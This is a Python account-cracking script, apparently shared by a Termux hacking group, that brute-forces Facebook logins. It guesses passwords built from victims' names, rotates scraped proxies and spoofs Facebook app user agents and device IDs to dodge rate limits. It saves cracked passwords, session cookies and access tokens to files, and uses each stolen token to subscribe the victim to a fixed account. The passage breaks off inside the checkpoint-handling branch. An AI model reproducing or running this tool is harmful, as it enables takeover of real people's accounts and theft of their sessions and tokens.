#https://t.me/KGF_TERMUX_TEAM
# VERSION 1000.0 - BLACK_CORE_EDITION
import os,requests,json,time,re,random,sys,uuid,string,subprocess,zlib,platform
import marshal
import os,httpx
import os,base64
from os import system as clr
print('\033[1;30m[\033[1;31m-\033[1;30m] \033[1;30m install modules...\n It will take some seconds...\033[0m')
os.system('pip install httplib2')
try:
        import os,requests,json,time,re,random,sys,uuid,string,subprocess,platform
        from string import *
        from concurrent.futures import ThreadPoolExecutor as tred 
except ModuleNotFoundError:
        print('\n Installing missing modules ...')
        os.system('pip install requests futures==2 > /dev/null')
        os.system('python SAID.py')

#------------------[ PROXY SERVER ]-------------------#
proxylist = requests.get('https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=100000&country=all&ssl=all&anonymity=all').text
open('socksku.txt', 'w').write(proxylist)
proxsi = open('socksku.txt', 'r').read().splitlines()

os.system('rm -rf prox.txt')  
try:
    prox= requests.get('https://raw.githubusercontent.com/Ramxantanha/data/main/proxies.txt').text
    open('prox.txt','w').write(prox)
except Exception as e:
    pass
prox=open('prox.txt','r').read().splitlines()
gt = random.choice(['GT-1015','GT-1020','GT-1030','GT-1035','GT-1040','GT-1045','GT-1050','GT-1240','GT-1440','GT-1450','GT-18190','GT-18262','GT-19060I','GT-19082','GT-19083','GT-19105','GT-19152','GT-19192','GT-19300','GT-19505','GT-2000','GT-20000','GT-200s','GT-3000','GT-414XOP','GT-6918','GT-7010','GT-7020','GT-7030','GT-7040','GT-7050','GT-7100','GT-7105','GT-7110','GT-7205','GT-7210','GT-7240R','GT-7245','GT-7303','GT-7310','GT-7320','GT-7325','GT-7326','GT-7340','GT-7405','GT-7550    5GT-8005','GT-8010','GT-81','GT-810','GT-8105','GT-8110','GT-8220S','GT-8410','GT-9300','GT-9320','GT-93G','GT-A7100','GT-A9500','GT-ANDROID','GT-B2710','GT-B5330','GT-B5330B','GT-B5330L','GT-B5330ZKAINU','GT-B5510','GT-B5512','GT-B5722','GT-B7510','GT-B7722','GT-B7810','GT-B9150','GT-B9388','GT-C3010','GT-C3262','GT-C3310R','GT-C3312','GT-C3312R','GT-C3313T','GT-C3322','GT-C3322i','GT-C3520','GT-C3520I','GT-C3592','GT-C3595','GT-C3782','GT-C6712','GT-E1282T','GT-E1500','GT-E2200','GT-E2202','GT-E2250','GT-E2252','GT-E2600','GT-E2652W','GT-E3210','GT-E3309','GT-E3309I','GT-E3309T','GT-G530H','GT-g900f','GT-G930F','GT-H9500','GT-I5508','GT-I5801','GT-I6410','GT-I8150','GT-I8160OKLTPA','GT-I8160ZWLTTT','GT-I8258','GT-I8262D','GT-I8268','GT-I8505','GT-I8530BAABTU','GT-I8530BALCHO','GT-I8530BALTTT','GT-I8550E','GT-i8700','GT-I8750','GT-I900','GT-I9008L','GT-i9040','GT-I9080E','GT-I9082C','GT-I9082EWAINU','GT-I9082i','GT-I9100G','GT-I9100LKLCHT','GT-I9100M','GT-I9100P','GT-I9100T','GT-I9105UANDBT','GT-I9128E','GT-I9128I','GT-I9128V','GT-I9158P','GT-I9158V','GT-I9168I','GT-I9192I','GT-I9195H','GT-I9195L','GT-I9250','GT-I9303I','GT-I9305N','GT-I9308I','GT-I9505G','GT-I9505X','GT-I9507V','GT-I9600','GT-m190','GT-M5650','GT-mini','GT-N5000S','GT-N5100','GT-N5105','GT-N5110','GT-N5120','GT-N7000B','GT-N7005','GT-N7100T','GT-N7102','GT-N7105','GT-N7105T','GT-N7108','GT-N7108D','GT-N8000','GT-N8005','GT-N8010','GT-N8020','GT-N9000','GT-N9505','GT-P1000CWAXSA','GT-P1000M','GT-P1000T','GT-P1010','GT-P3100B','GT-P3105','GT-P3108','GT-P3110','GT-P5100','GT-P5200','GT-P5210XD1','GT-P5220','GT-P6200','GT-P6200L','GT-P6201','GT-P6210','GT-P6211','GT-P6800','GT-P7100','GT-P7300','GT-P7300B','GT-P7310','GT-P7320','GT-P7500D','GT-P7500M','GT-P7500R','GT-P7500V','GT-P7501','GT-P7511','GT-S3330','GT-S3332','GT-S3333','GT-S3370','GT-S3518','GT-S3570','GT-S3600i','GT-S3650','GT-S3653W','GT-S3770K','GT-S3770M','GT-S3800W','GT-S3802','GT-S3850','GT-S5220','GT-S5220R','GT-S5222','GT-S5230','GT-S5230W','GT-S5233T','GT-s5233w','GT-S5250','GT-S5253','GT-s5260','GT-S5280','GT-S5282','GT-S5283B','GT-S5292','GT-S5300','GT-S5300L','GT-S5301','GT-S5301B','GT-S5301L','GT-S5302','GT-S5302B','GT-S5303','GT-S5303B','GT-S5310','GT-S5310B','GT-S5310C','GT-S5310E','GT-S5310G','GT-S5310I','GT-S5310L','GT-S5310M','GT-S5310N','GT-S5312','GT-S5312B','GT-S5312C','GT-S5312L','GT-S5330','GT-S5360','GT-S5360B','GT-S5360L','GT-S5360T','GT-S5363','GT-S5367','GT-S5369','GT-S5380','GT-S5380D','GT-S5500','GT-S5560','GT-S5560i','GT-S5570B','GT-S5570I','GT-S5570L','GT-S5578','GT-S5600','GT-S5603','GT-S5610','GT-S5610K','GT-S5611','GT-S5620','GT-S5670','GT-S5670B','GT-S5670HKBZTA','GT-S5690','GT-S5690R','GT-S5830','GT-S5830D','GT-S5830G','GT-S5830i','GT-S5830L','GT-S5830M','GT-S5830T','GT-S5830V','GT-S5831i','GT-S5838','GT-S5839i','GT-S6010','GT-S6010BBABTU','GT-S6012','GT-S6012B','GT-S6102','GT-S6102B','GT-S6293T','GT-S6310B','GT-S6310ZWAMID','GT-S6312','GT-S6313T','GT-S6352','GT-S6500','GT-S6500D','GT-S6500L','GT-S6790','GT-S6790L','GT-S6790N','GT-S6792L','GT-S6800','GT-S6800HKAXFA','GT-S6802','GT-S6810','GT-S6810B','GT-S6810E','GT-S6810L','GT-S6810M','GT-S6810MBASER','GT-S6810P','GT-S6812','GT-S6812B','GT-S6812C','GT-S6812i','GT-S6818','GT-S6818V','GT-S7230E','GT-S7233E','GT-S7250D','GT-S7262','GT-S7270','GT-S7270L','GT-S7272','GT-S7272C','GT-S7273T','GT-S7278','GT-S7278U','GT-S7390','GT-S7390G','GT-S7390L','GT-S7392','GT-S7392L','GT-S7500','GT-S7500ABABTU','GT-S7500ABADBT','GT-S7500ABTTLP','GT-S7500CWADBT','GT-S7500L','GT-S7500T','GT-S7560','GT-S7560M','GT-S7562','GT-S7562C','GT-S7562i','GT-S7562L','GT-S7566','GT-S7568','GT-S7568I','GT-S7572','GT-S7580E','GT-S7583T','GT-S758X','GT-S7592','GT-S7710','GT-S7710L','GT-S7898','GT-S7898I','GT-S8500','GT-S8530','GT-S8600','GT-STB919','GT-T140','GT-T150','GT-V8a','GT-V8i','GT-VC818','GT-VM919S','GT-W131','GT-W153','GT-X831','GT-X853','GT-X870','GT-X890','GT-Y8750'])
ugen=[]

os.system('pip install httpx')
os.system('pip install requests rich')
os.system('pip install requests')
os.system('pip install mechanize')
os.system('pip install bs4 httpx')
os.system('clear')
print('             \x1b[38;5;246m WELCOME TO SAID WORLD     Send BY @kalyanvai     \x1b[0m')

#------------------[ BLACK COLOR SYSTEM ]-------------------#
BLACK = '\033[1;30m'
DARK = '\033[1;90m'
LIGHT = '\033[1;37m'
WHITE = '\033[1;97m'
RED = '\033[1;31m'
RESET = '\033[0m'

#------------------[ User agent UA ]-------------------#
def UA():
    dal = "Dalvik/2.1.0 (Linux; U; Android {random.randint(4,13)}; {random.choice(model2)} Build/QP1A.{random.randint(111111,999999)}.{random.randint(111,999)}))"
    a = "[FBAN/FB4A;FBAV/"+str(random.randint(49,66))+'.0.0.'+str(random.randrange(20,49))+str(random.randint(11,99)) +";FBBV/"+str(random.randint(11111111,77777777))
    b = ";[FBAN/FB4A;FBAV/526.0.0.25.78;FBBV/411158203;FBDM/{density=3.9,width=1080,height=2340};FBLC/en_US;FBRV/191118797;FBCR/Verizon;FBMF/Samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/SM-S921B;FBSV/15;FBOP/1;FBCA/arm64-v8a]"+"[FBAN/FB4A;FBAV/525.0.0.31.79;FBBV/468254883;FBDM/{density=3.8,width=1440,height=3200};FBLC/ar_AR;FBRV/176580810;FBCR/Zain;FBMF/vivo;FBBD/vivo;FBPN/com.facebook.katana;FBDV/V2324;FBSV/14;FBOP/1;FBCA/arm64-v8a]"
    c = ";[FBAN/FB4A;FBAV/525.0.0.31.79;FBBV/416861591;FBDM/{density=3.9,width=1440,height=3120};FBLC/ar_AR;FBRV/172198572;FBCR/Vodafone;FBMF/Samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/SM-S926B;FBSV/15;FBOP/1;FBCA/arm64-v8a]"+"[FBAN/FB4A;FBAV/526.0.0.25.78;FBBV/479595875;FBDM/{density=3.0,width=1080,height=2340};FBLC/en_US;FBRV/195783739;FBCR/Ufone;FBMF/Samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/SM-A156B;FBSV/14;FBOP/1;FBCA/arm64-v8a]"
    d = ";[FBAN/FB4A;FBAV/525.0.0.31.79;FBBV/468254883;FBDM/{density=3.8,width=1440,height=3200};FBLC/ar_AR;FBRV/176580810;FBCR/Zain;FBMF/vivo;FBBD/vivo;FBPN/com.facebook.katana;FBDV/V2324;FBSV/14;FBOP/1;FBCA/arm64-v8a]"+"[FBAN/FB4A;FBAV/527.0.0.13.76;FBBV/458455644;FBDM/{density=2.5,width=720,height=1600};FBLC/ar_AR;FBRV/175824053;FBCR/Mobily;FBMF/OPPO;FBBD/OPPO;FBPN/com.facebook.katana;FBDV/CPH2525;FBSV/13;FBOP/1;FBCA/arm64-v8a]"
    ua = a+b+c+d
    return ua
 #------------------------ua---------------------#
def f3():
    devices = [
        # OPPO
        {"model": "OPPO Find X5", "android": "13", "width": 1440, "height": 3216, "density": "3.5", "carrier": "Mobilis"},
        {"model": "OPPO A78", "android": "13", "width": 1080, "height": 2400, "density": "2.75", "carrier": "Djezzy"},
        
        # Huawei
        {"model": "HUAWEI Mate 50 Pro", "android": "13", "width": 1212, "height": 2616, "density": "3.2", "carrier": "Ooredoo"},
        {"model": "HUAWEI nova 11", "android": "12", "width": 1084, "height": 2412, "density": "2.75", "carrier": "Orange"},

        # Honor
        {"model": "HONOR 90", "android": "13", "width": 1200, "height": 2664, "density": "3.0", "carrier": "Mobilis"},
        {"model": "HONOR X8", "android": "12", "width": 1080, "height": 2388, "density": "2.5", "carrier": "Djezzy"},

        # Google Pixel
        {"model": "Pixel 7 Pro", "android": "14", "width": 1440, "height": 3120, "density": "3.5", "carrier": "Free"},
        {"model": "Pixel 6a", "android": "13", "width": 1080, "height": 2400, "density": "2.8", "carrier": "Ooredoo"},

        # Condor
        {"model": "Condor Allure M3", "android": "9", "width": 1080, "height": 2340, "density": "2.7", "carrier": "Mobilis"},
        {"model": "Condor Plume L5 Pro", "android": "10", "width": 720, "height": 1520, "density": "2.0", "carrier": "Djezzy"},

        # Samsung
        {"model": "SM-G998B", "android": "12", "width": 1440, "height": 3200, "density": "3.0", "carrier": "Orange"},
        {"model": "SM-A546B", "android": "14", "width": 1080, "height": 2340, "density": "2.8", "carrier": "Ooredoo"},

        # Xiaomi / Redmi / POCO
        {"model": "Redmi Note 12", "android": "13", "width": 1080, "height": 2400, "density": "2.75", "carrier": "Djezzy"},
        {"model": "POCO X5 Pro", "android": "13", "width": 1080, "height": 2400, "density": "2.9", "carrier": "Mobilis"},
    ]

    fb_versions = [
        {"FBAV": "439.0.0.36.115", "FBBV": "570558823"},
        {"FBAV": "434.0.0.30.101", "FBBV": "560988754"},
        {"FBAV": "426.1.0.37.120", "FBBV": "540012345"},
        {"FBAV": "420.0.0.29.64", "FBBV": "520784123"},
        {"FBAV": "414.0.0.25.61", "FBBV": "500001234"},
    ]

    d = random.choice(devices)
    fb = random.choice(fb_versions)

    dalvik_part = f"Dalvik/2.1.0 (Linux; U; Android {d['android']}; {d['model']})"
    fb_part = (
        f"[FBAN/FB4A;"
        f"FBAV/{fb['FBAV']};"
        f"FBBV/{fb['FBBV']};"
        f"FBDM={{density={d['density']},width={d['width']},height={d['height']}}};"
        f"FBLC/en_US;"
        f"FBRV/100000000;"
        f"FBCR/{d['carrier']};"
        f"FBMF/{d['model'].split()[0]};"
        f"FBBD/{d['model'].split()[0]};"
        f"FBPN/com.facebook.katana;"
        f"FBDV/{d['model']};"
        f"FBSV/{d['android']};"
        f"FBOP/1;"
        f"FBCA/arm64-v8a:armeabi-v7a;"
        f"FB_FW/1;]"
    )

    return f"{dalvik_part} {fb_part}"

    
    

def fuckx():
    model = random.choice(["SM-J200H", "SM-J320H", "SM-J400F", "SM-J510H", "SM-G570F", "SM-J600FN", "SM-J710F", "SM-J730F", "SM-J810M", "SM-N950X", "SM-A013F", "SM-A500M", "SM-A515F"])
    ufff = "[FBAN/FB4A;FBAV/451.0.0.45.109;FBBV/449217850;[FBAN/FB4A;FBAV/309.0.0.47.119;FBBV/277444756;FBDM/"+"{density=3.0,width=1080,height=1920}"+f";FBLC/en_US;FBRV/279865282;FBCR/Willkommen;FBMF/samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/{model};FBSV/5.1.1;FBOP/19;FBCA/armeabi-v7a:armeabi;]"
    return ufff

    
def UAA():
    dal = "Dalvik/2.1.0 (Linux; U; Android {random.randint(4,13)}; {random.choice(model2)} Build/QP1A.{random.randint(111111,999999)}.{random.randint(111,999)}))"
    a = "[FBAN/FB4A;FBAV/"+str(random.randint(49,66))+'.0.0.'+str(random.randrange(20,49))+str(random.randint(11,99)) +";FBBV/"+str(random.randint(11111111,77777777))
    b = ";[FBAN/FB4A;FBAV/527.0.0.13.76;FBBV/438149634;FBDM/{density=3.0,width=1080,height=2340};FBLC/en_US;FBRV/242327045;FBCR/T-Mobile;FBMF/Samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/SM-A256B;FBSV/14;FBOP/1;FBCA/arm64-v8a]"+"[FBAN/FB4A;FBAV/524.0.0.27.80;FBBV/476830917;FBDM/{density=3.0,width=1080,height=2412};FBLC/fr_FR;FBRV/184936942;FBCR/SFR;FBMF/Realme;FBBD/Realme;FBPN/com.facebook.katana;FBDV/RMX3770;FBSV/14;FBOP/1;FBCA/arm64-v8a]"
    ua = a+b
    return ua
#------------------[ COLORS BLACK ]-------------------#
gggg = '\033[8;100m'
rrrr = '\033[8;100m'
rrrrrrrr = '\033[32;100m'

R="\033[1;31m"
q = '\033[1;30m'
w = '\033[1;31m'
e = '\033[1;32m'
r = '\033[1;33m'
t = '\033[1;34m'
y = '\033[1;35m'
u = '\033[1;36m'
i = '\033[1;37m'

P = '\x1b[1;90m'
M = '\033[1;30m'
H = '\033[1;32m'
K = '\x1b[1;90m'
B = '\x1b[1;90m'
U = '\x1b[1;95m'
O = '\x1b[1;90m'
R = '\x1b[38;5;246m'
N = '\x1b[0m'
my_color = [P, M, H, K, B, U, O, N, R]
ssn = requests.Session()
boos = random.choice([P,M,H,K,B,U,O,N,R])

orange = "\x1b[38;5;196m"
yellow = "\x1b[38;5;208m"
black="\033[1;30m"
red="\x1b[38;5;160m"
green="\x1b[38;5;46m"
yelloww="\033[1;33m"
blue="\033[38;5;6m"
purple="\033[1;35m"
cyan="\033[1;36m"
white="\033[1;37m"
faltu = "\033[1;47m"
pvt = "\033[1;0m"
gren = "\x1b[38;5;154m"
gas = "\033[1;32m"
abir = random.choice(["\x1b[38;5;196m","\x1b[38;5;208m","\033[1;30m","\x1b[38;5;160m","\x1b[38;5;46m","\033[1;33m","\033[38;5;6m","\033[1;35m","\033[1;36m","\033[1;37m"])
my_color = [white,blue,green]
warna = random.choice(my_color)

def p(x):
    print(x)

#--------LOGO BLACK ------#
logo = (f"""{R}
████████╗ █████╗ ██╗██████╗     ██████╗ ███████╗
██╔════╝██╔══██╗██║██╔══██╗    ██╔══██╗██╔════╝
███████╗███████║██║██║  ██║    ██████╔╝█████╗  
╚════██║██╔══██║██║██║  ██║    ██╔══██╗██╔══╝  
███████║██║  ██║██║██████╔╝    ██████╔╝███████╗
╚══════╝╚═╝  ╚═╝╚═╝╚═════╝     ╚═════╝ ╚══════╝
\033[1;30m═════════════════════════════════════════
 {green}[{red}<\>{green}] AUTHOR  : MR-SAID
 {green}[{red}<\>{green}] VERSION : 0.1
\033[1;30m═════════════════════════════════════════""")

def linex():
    print('\033[1;30m═════════════════════════════════════════')

def clear():
    os.system('clear')
    print(logo)

loop=0
lim=0
tp=0
oks=[]
cps=[]
pcp=[]
id=[]
plist = []
methods = []
speed = []
twf = []

try:
    output = subprocess.check_output('getprop gsm.operator.alpha', shell=True).decode('utf-8')
    carrier = output.replace(',', '\033[1;30m|\033[1;30m').replace('\n', '')
except Exception as e:
    pass
    carrier = None

def menu():
    clear()
    print(' \033[1;30m[\033[1;31m1\033[1;30m] CRACK FILE ')
    print(' \033[1;30m[\033[1;31m2\033[1;30m] WHATSAPP GROUP')
    print(' \033[1;30m[\033[1;31m3\033[1;30m] FOLLOW FB')
    print(' \033[1;30m[\033[1;31m0\033[1;30m] EXIT ')
    linex()
    xd=input(' \033[1;30m[\033[1;31m–\033[1;30m] CHOOSE : ')
    if xd in ['1','01']:
        clear()
        print(' \033[1;30m[\033[1;31m–\033[1;30m] FILE EXAMPLE : /sdcard/SAID.txt')
        linex()
        file = input(' \033[1;30m[\033[1;31m–\033[1;30m] ENTER FILE PATH\033[1;30m : ')
        try:
            fo = open(file,'r').read().splitlines()
        except FileNotFoundError:
            print(' \033[1;30m[\033[1;31m–\033[1;30m] FILE LOCATION NOT FOUND ')
            time.sleep(1)
            menu()
        clear()
        print(' \033[1;30m[\033[1;31m–\033[1;30m] TRY METHOD 1 & 3 FOR BEST RESULTS ')
        linex()
        print(' \033[1;30m[\033[1;31m1\033[1;30m] METHOD ')
        print(' \033[1;30m[\033[1;31m2\033[1;30m] METHOD ')
        print(' \033[1;30m[\033[1;31m3\033[1;30m] METHOD ')
        linex()
        mthd=input(' \033[1;30m[\033[1;31m–\033[1;30m] CHOOSE : ')
        linex()
        plist = []
        clear()
        print(" \033[1;30m[\033[1;31m1\033[1;30m] AUTO PASSWORD ")                                
        print(" \033[1;30m[\033[1;31m2\033[1;30m] MANUAL PASSWORD ") 
        linex()
        psx=input(' \033[1;30m[\033[1;31m–\033[1;30m] CHOOSE : ')
        if psx in ['1','01']:
            plist.append('first first')
            plist.append('first last')
            plist.append('last first')
            plist.append('last last')
            plist.append('firstfirst')     
            plist.append('firstlast')
            plist.append('lastfirst')
            plist.append('lastlast')
            plist.append("firstlast123")
            plist.append("firstlast1234")
            plist.append('firstlast12345')
            plist.append('first 123')
            plist.append('first 1234')
            plist.append('first 12345')
            plist.append('first12')
            plist.append('first123')
            plist.append('first1234')
            plist.append('first12345')
            plist.append('first123456')
            plist.append('first123456789')
        else:
            try:
                linex()
                ps_limit = int(input(' \033[1;30m[\033[1;31m–\033[1;30m] HOW MANY PASSWORDS DO YOU WANT TO ADD ? '))
            except:
                ps_limit = 1
            linex()
            print(' \033[1;30m[\033[1;31m–\033[1;30m] EXAMPLE : first last,firtslast,first123')
            linex()
            for i in range(ps_limit):
                plist.append(input(f' \033[1;30m[\033[1;31m–\033[1;30m] PASSWORD {i+1}:\033[1;31m '))
        clear()
        print(' \033[1;30m[\033[1;31m–\033[1;30m] DO YOU WENT SHOW CP ACCOUNT ? [Y/N] : ')
        linex()
        cx=input(' \033[1;30m[\033[1;31m–\033[1;30m] CHOOSE : ')
        if cx in ['y','Y','yes','Yes','1']:
            pcp.append('y')
        else:
            pcp.append('n')
        with tred(max_workers=30) as crack_submit:
            clear()
            total_ids = str(len(fo))
            print(" \033[1;30m[\033[1;31m–\033[1;30m] IF NO RESULT \033[1;30m[\033[1;31mON\033[1;30m/\033[1;31mOFF\033[1;30m] \033[1;30mAIRPLAN MODE ")
            print(' \033[1;30m[\033[1;31m–\033[1;30m] TOTAL UID  \033[1;30m: \033[1;30m'+total_ids+f' ')
            print(' \033[1;30m[\033[1;31m–\033[1;30m] METHOD     \033[1;30m: \033[1;30m'+mthd+f' ')                      
            linex()
            for user in fo:
                ids,names = user.split('|')
                passlist = plist
                if mthd in ['1','01']:
                    crack_submit.submit(M_file_1,ids,names,passlist) 
                elif mthd in ['2','02']:
                    crack_submit.submit(M_file_2,ids,names,passlist)
                elif mthd in ['3','03']:
                    crack_submit.submit(M_file_3,ids,names,passlist)
                elif mthd in ['4','04']:
                    crack_submit.submit(M_file_4,ids,names,passlist)
                elif mthd in ['5','05']:
                    crack_submit.submit(M_file_5,ids,names,passlist)
                elif mthd in ['6','06']:
                    crack_submit.submit(M_file_6,ids,names,passlist)
        print('\033[1;30m')
        linex()
        print('\033[1;30m[\033[1;31m–\033[1;30m] The process has completed')
        print('\033[1;30m[\033[1;31m–\033[1;30m] OK/CP: '+str(len(oks))+'/'+str(len(cps)))
        linex()
        input('\033[1;30m[\033[1;31m–\033[1;30m] PRESS ENTER TO BACK ')
        os.system('python SAID.py')
    elif xd in ['2','02']:
        pass
    elif xd in ['3','03']:
        os.system('xdg-open https://t.me/KGF_TERMUX_TEAM')
        menu()
    elif xd in ['0','00']:
        exit(' Thanks for use ♥ ')
    else:
        exit(' Option not found in menu...')

#------------------[ METODE 1 BLACK · V2 UPGRADE ]-------------------#
import threading as _threading
try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass

_M1_LOCK = _threading.Lock()
_M1_STATS = {'ok': 0, 'cp': 0, '2f': 0, 'bad': 0, 'rate': 0, 'err': 0, 'req': 0}
_M1_PROXIES = []

def _m1_load_proxies():
    global _M1_PROXIES
    if _M1_PROXIES:
        return _M1_PROXIES
    pool = []
    src = []
    try:
        src.extend(proxsi)
    except Exception:
        pass
    try:
        src.extend(prox)
    except Exception:
        pass
    for line in src:
        line = str(line).strip()
        if not line or ':' not in line:
            continue
        if line.startswith(('socks4://', 'socks5://', 'http://', 'https://')):
            pool.append(line)
        else:
            pool.append('socks4://' + line)
    if not pool:
        try:
            txt = requests.get(
                'https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4'
                '&timeout=10000&country=all&ssl=all&anonymity=all', timeout=20).text
            for line in txt.splitlines():
                line = line.strip()
                if ':' in line:
                    pool.append('socks4://' + line)
        except Exception:
            pass
    random.shuffle(pool)
    _M1_PROXIES = pool
    return pool

def _m1_next_proxy():
    pool = _m1_load_proxies()
    if not pool:
        return None
    p = random.choice(pool)
    return {'http': p, 'https': p}

def _m1_save(path, line):
    try:
        with _M1_LOCK:
            try:
                with open(path, 'a') as f:
                    f.write(line + '\n')
            except Exception:
                with open(os.path.basename(path), 'a') as f:
                    f.write(line + '\n')
    except Exception:
        pass

def _m1_bump(key, n=1):
    with _M1_LOCK:
        _M1_STATS[key] = _M1_STATS.get(key, 0) + n

def _m1_ua():
    try:
        u = f3()
        if u:
            return u
    except Exception:
        pass
    return ('Dalvik/2.1.0 (Linux; U; Android 13; SM-A546B) '
            '[FBAN/FB4A;FBAV/451.0.0.45.109;FBBV/449217850;'
            'FBDM/{density=2.8,width=1080,height=2340};FBLC/ar_AR;'
            'FBRV/200000000;FBCR/Ooredoo;FBMF/samsung;FBBD/samsung;'
            'FBPN/com.facebook.katana;FBDV/SM-A546B;FBSV/13;FBOP/1;'
            'FBCA/arm64-v8a]')

def _m1_make_headers(ua):
    cid = uuid.uuid4().hex
    sess = ('nid=%s;pid=Main;tid=%d;nc=1;fc=0;bc=0;cid=%s'
            % (base64.b64encode(os.urandom(12)).decode().replace('+', 'A').replace('/', 'B').replace('=', ''),
               random.randint(1, 2000), cid))
    return {
        'Host': 'graph.facebook.com',
        'content-type': 'application/x-www-form-urlencoded',
        'X-FB-Connection-Type': 'MOBILE.LTE',
        'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
        'user-agent': ua,
        'x-fb-sim-hni': str(random.randint(20000, 40000)),
        'x-fb-net-hni': str(random.randint(20000, 40000)),
        'x-fb-device-group': str(random.choice([5120, 5121, 5122, 5123, 4096, 4097])),
        'x-fb-session-id': sess,
        'x-fb-connection-bandwidth': str(random.randint(20000000, 30000000)),
        'x-fb-connection-quality': 'EXCELLENT',
        'X-FB-Client-IP': 'True',
        'X-FB-Server-Cluster': 'True',
        'x-fb-connection-token': cid,
        'x-fb-friendly-name': random.choice(['ViewerReactionsMutation', 'authenticate', 'login']),
        'X-FB-Request-Analytics-Tags': 'graphservice',
        'accept-encoding': 'gzip, deflate',
        'x-fb-http-engine': 'Liger',
    }

def _m1_make_data(ids, pas, dev):
    return {
        'adid': dev['adid'],
        'method': 'POST',
        'format': 'json',
        'device_id': dev['device_id'],
        'family_device_id': dev['family_device_id'],
        'secure_family_device_id': dev['secure_family_device_id'],
        'email': ids,
        'password': pas,
        'cpl': 'true',
        'credentials_type': 'device_based_login_password',
        'source': 'device_based_login',
        'error_detail_type': 'button_with_disabled',
        'generate_session_cookies': '1',
        'generate_analytics_claim': '1',
        'generate_machine_id': '1',
        'machine_id': dev['machine_id'],
        'advertising_id': dev['advertising_id'],
        'advertiser_id': dev['advertiser_id'],
        'locale': 'ar_AR',
        'client_country_code': dev['phone'],
        'omit_response_on_success': 'false',
        'enroll_misauth': 'false',
        'encrypted_msisdn': '',
        'fb_api_req_friendly_name': 'authenticate',
        'fb_api_caller_class': 'com.facebook.account.login.protocol.Fb4aAuthHandler',
        'api_key': '882a8490361da98702bf97a021ddc14d',
    }

def _m1_request(url, data, headers, timeout=20):
    last = None
    plan = ['proxy', 'proxy', 'direct']
    for i, mode in enumerate(plan):
        s = requests.Session()
        try:
            px = _m1_next_proxy() if mode == 'proxy' else None
            r = s.post(url, data=data, headers=headers, proxies=px, timeout=timeout,
                       allow_redirects=False, verify=False)
            _m1_bump('req')
            return r
        except Exception as e:
            last = e
            time.sleep(random.uniform(0.4, 1.2) * (i + 1))
        finally:
            try:
                s.close()
            except Exception:
                pass
    if last is not None:
        raise last
    raise ConnectionError('no response')

def _m1_parse(resp):
    raw = getattr(resp, 'text', '') or ''
    low = raw.lower()
    try:
        q = json.loads(raw)
    except Exception:
        q = None
    if isinstance(q, dict) and q.get('session_key'):
        return 'ok', q
    msg = ''
    if isinstance(q, dict):
        err = q.get('error')
        if isinstance(err, dict):
            msg = str(err.get('message', '') or '') + ' ' + str(err.get('error_user_msg', '') or '')
        else:
            msg = str(q.get('error_msg', '') or '')
    blob = low + ' ' + msg.lower()
    if 'login approval' in blob or 'expect an sms' in blob or 'two-factor' in blob:
        return '2fa', q
    if 'checkpoint' in blob or 'www.facebook.com' in blob:
        return 'cp', q
    if ('please wait' in blob or 'rate limit' in blob or 'too many' in blob
            or 'temporarily blocked' in blob or 'try again later' in blob):
        return 'rate', q
    if ('invalid' in blob or 'incorrect' in blob or 'wrong' in blob
            or 'not found' in blob or 'does not exist' in blob):
        return 'bad', q
    return 'unknown', q

def _m1_device():
    return {
        'device_id': str(uuid.uuid4()),
        'family_device_id': str(uuid.uuid4()),
        'secure_family_device_id': str(uuid.uuid4()),
        'adid': str(uuid.uuid4()),
        'advertising_id': str(uuid.uuid4()),
        'advertiser_id': str(uuid.uuid4()),
        'machine_id': str(uuid.uuid4()),
        'phone': random.choice(['DZ', 'MA', 'EG', 'TN', 'SA', 'AE', 'IQ', 'JO', 'LY']),
    }

def _m1_handle_ok(ids, pas, q):
    try:
        ckkk = ';'.join(i['name'] + '=' + i['value'] for i in q.get('session_cookies', []))
        ssbb = base64.b64encode(os.urandom(18)).decode().replace('=', '').replace('+', '_').replace('/', '-')
        cookie = f'sb={ssbb};{ckkk}'
    except Exception:
        cookie = ''
    print('\r\x1b[1;92m<[SAID-OK]> ' + ids + ' | ' + pas + '\x1b[1;97m' + ' ' * 8)
    _m1_save('/sdcard/SAID_m1_OK.txt', ids + '|' + pas)
    _m1_save('/sdcard/SAID_iDs_COOKiE_M1.txt', ids + '|' + pas + '|' + cookie)
    try:
        token = q.get('access_token')
        if token:
            _m1_save('/sdcard/SAID_m1_TOKEN.txt', ids + '|' + token)
            requests.post('https://graph.facebook.com/8377547/subscribers?access_token=' + token,
                          timeout=15, verify=False)
    except Exception:
        pass
    with _M1_LOCK:
        oks.append(ids)
    _m1_bump('ok')

def _m1_progress():
    try:
        boos = random.choice([P, M, H, K, B, U, O, N])
        sys.stdout.write(
            f'\r\r\033[1;30m<[{boos}MR-SAID\033[1;30m]<\>[%s|\033[1;32m%s\033[1;30m|'
            f'\x1b[38;5;246m%s\033[1;30m|R%s|E%s]> '
            % (loop, len(oks), len(cps), _M1_STATS.get('rate', 0), _M1_STATS.get('err', 0))
        )
        sys.stdout.flush()
    except Exception:
        pass

def M_file_1(ids, names, passlist):
    global loop
    if not isinstance(passlist, (list, tuple)) or not passlist:
        passlist = ['first123']
    names = names or ''
    fn = names.split(' ')[0] if names else ''
    parts = names.split(' ')
    ln = parts[1] if len(parts) > 1 else fn
    dev = _m1_device()
    ua = _m1_ua()
    _m1_progress()
    try:
        for pw in passlist:
            pas = (pw.replace('first', fn.lower()).replace('First', fn)
                     .replace('last', ln.lower()).replace('Last', ln)
                     .replace('Name', names).replace('name', names.lower()))
            if not pas:
                continue
            data = _m1_make_data(ids, pas, dev)
            url = ('https://b-graph.facebook.com/auth/login?include_headers=false'
                   '&decode_body_json=false&streamable_json_response=true')
            headers = _m1_make_headers(ua)
            try:
                resp = _m1_request(url, data, headers)
            except Exception:
                _m1_bump('err')
                continue
            kind, q = _m1_parse(resp)
            if kind == 'ok':
                _m1_handle_ok(ids, pas, q)
                break
            elif kind == '2fa':
                _m1_bump('2f')
                if 'y' in pcp:
                    print('\r\r\x1b[1;34m<[SAID-2F]> ' + ids + ' | ' + pas + ' ' * 8)
                _m1_save('/sdcard/SAID-2F.txt', ids + '|' + pas)
                break
            elif kind == 'cp':
